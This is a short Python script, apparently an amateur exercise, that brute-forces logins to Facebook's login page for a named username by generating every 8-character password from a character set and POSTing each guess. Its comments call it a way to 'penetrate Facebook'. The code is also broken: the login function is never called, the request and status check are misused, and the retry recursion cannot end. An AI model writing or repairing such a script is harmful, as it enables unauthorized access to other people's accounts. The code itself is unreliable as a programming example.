import requests
import itertools
def brute_force_learn(char_set,password_length):#define the function to perform brute force
   for password_tuple in itertools.product(char_set,repeat=password_length):#use for loop to iterate through,since its a tuple
      password=''.join(password_tuple)#join the characters to come up with a word/string/integer
      print(password)
      #define the function to penetrate Facebook
      def  acess_fun():# still within the bruteforce function as you can see
         url="https://www.facebook.com/login.php"#pass in your url
         username="Binary Wishes"#pass in your username
         #send a request using post method and pass in url,username and password
         requests.post(url,username,password)
         if requests.status_codes==200:#status code 200 means ok or succesful
            print("Login succesful")
         else:
            print("Attempting password...")
            acess_fun()#function call
      
char_set='abcdefghijklmnopqrstuvwxzABCDEFGHIJKLMNOPQRST1234@#$_&"+-+!?/'
#Define the character set
length=8
#Define the length of the passwords to generate

brute_force_learn(char_set,length)

#call the main  function

     
